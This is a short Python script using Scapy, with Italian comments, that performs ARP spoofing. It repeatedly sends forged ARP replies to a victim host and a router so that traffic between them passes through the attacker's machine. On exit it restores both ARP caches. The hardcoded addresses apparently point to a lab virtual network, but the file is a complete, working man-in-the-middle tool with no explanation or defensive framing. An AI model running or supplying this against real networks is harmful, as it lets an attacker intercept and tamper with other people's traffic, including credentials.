import time
from scapy.all import ARP, send


def vittima_spoof(victim_ip: str, victim_mac: str, fake_mac: str, fake_ip: str) -> None:
    """Invia un pacchetto ARP reply falsificato al target."""
    arp_reply = ARP(
        op=2,          # 2 = ARP reply (is-at)
        pdst=victim_ip,
        hwdst=victim_mac,
        hwsrc=fake_mac,
        psrc=fake_ip,
    )
    send(arp_reply, verbose=False)


def router_spoof(router_ip: str, router_mac: str, fake_mac: str, fake_ip: str) -> None:
    """Invia un pacchetto ARP reply falsificato al router."""
    arp_reply = ARP(
        op=2,          # 2 = ARP reply (is-at)
        pdst=router_ip,
        hwdst=router_mac,
        hwsrc=fake_mac,
        psrc=fake_ip,
    )
    send(arp_reply, verbose=False)


def leaving_quietly(victim_ip: str, victim_mac: str, router_ip: str, router_mac: str) -> None:
    """Ripristina le associazioni IP-MAC legittime su router e target."""
    # Ripristina la cache ARP del router per il target
    router_restore = ARP(
        op=2,
        pdst=router_ip,
        hwdst=router_mac,
        hwsrc=victim_mac,
        psrc=victim_ip,
    )
    send(router_restore, count=3, verbose=False)

    # Ripristina la cache ARP del target per il router
    victim_restore = ARP(
        op=2,
        pdst=victim_ip,
        hwdst=victim_mac,
        hwsrc=router_mac,
        psrc=router_ip,
    )
    send(victim_restore, count=3, verbose=False)


if __name__ == "__main__":
    victim_ip = "192.168.217.132"
    victim_mac = "00:0c:29:f7:58:9e"
    router_ip = "192.168.217.2"
    router_mac = "00:50:56:ff:b5:09"
    attacker_mac = "00:0c:29:83:4a:81"

    try:
        while True:
            vittima_spoof(victim_ip, victim_mac, attacker_mac, router_ip)
            router_spoof(router_ip, router_mac, attacker_mac, victim_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        leaving_quietly(victim_ip, victim_mac, router_ip, router_mac)
        print("Exiting... ARP tables have been restored.")